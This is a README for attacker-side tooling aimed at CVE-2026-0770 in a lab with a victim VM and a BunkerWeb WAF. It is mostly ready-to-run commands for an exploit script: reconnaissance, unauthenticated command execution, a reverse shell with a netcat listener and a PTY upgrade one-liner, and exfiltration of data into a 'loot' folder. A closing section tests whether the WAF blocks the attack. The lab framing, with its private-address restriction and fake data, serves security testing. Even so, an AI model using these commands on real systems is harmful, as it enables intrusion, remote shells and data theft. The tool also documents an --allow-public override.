# Attacker tooling — CVE-2026-0770

Runs on the **attacker VM** (Kali or any Linux). Needs only Python 3 (standard
library). Attribution and the list of local changes: see [UPSTREAM.md](UPSTREAM.md).

> Lab use only. The tool refuses any target that is not loopback or a private
> (RFC1918) address unless you pass `--allow-public`.

## Quick reference

Set the target (VM demo: the victim VM's host-only IP; host smoke test: `127.0.0.1`):

```bash
VICTIM=192.168.56.10        # victim VM host-only NIC (example)
DIRECT=$VICTIM:7860         # direct, no WAF
WAF=$VICTIM:8080            # through BunkerWeb
```

### Reconnaissance
```bash
python3 exploit.py $DIRECT --mode recon
```

### Execution (resolves "does it work unauthenticated?")
```bash
python3 exploit.py $DIRECT --mode exec --auth none --cmd id
# try other auth modes if needed:
python3 exploit.py $DIRECT --mode exec --auth default --cmd id
```

### Reverse shell
Start the listener on the attacker VM first:
```bash
nc -lvnp 4444            # or: ncat -lvnp 4444   /   socat file:`tty`,raw,echo=0 tcp-listen:4444
```
Then, from another terminal:
```bash
python3 exploit.py $DIRECT --mode shell --lhost <attacker-ip> --lport 4444
```
Upgrade the shell to a PTY once connected:
```bash
python3 -c 'import pty;pty.spawn("/bin/sh")'
```

### Exfiltration (fake test data only)
```bash
python3 exploit.py $DIRECT --mode exfil --out loot
ls -la loot/
```

### Everything except the interactive shell
```bash
python3 exploit.py $DIRECT --mode full --cmd id --out loot
```

## Testing the WAF

Point the same commands at `$WAF` instead of `$DIRECT`:

```bash
python3 exploit.py $WAF --mode exec --auth none --cmd id      # default-rule mode
# then enable the custom rule on the victim (see victim/.env) and repeat:
python3 exploit.py $WAF --mode exec --auth none --cmd id      # expect: blocked
```
The tool reports the HTTP status; a `403` from the custom rule is a **blocked**
result, not a failure of the tool.
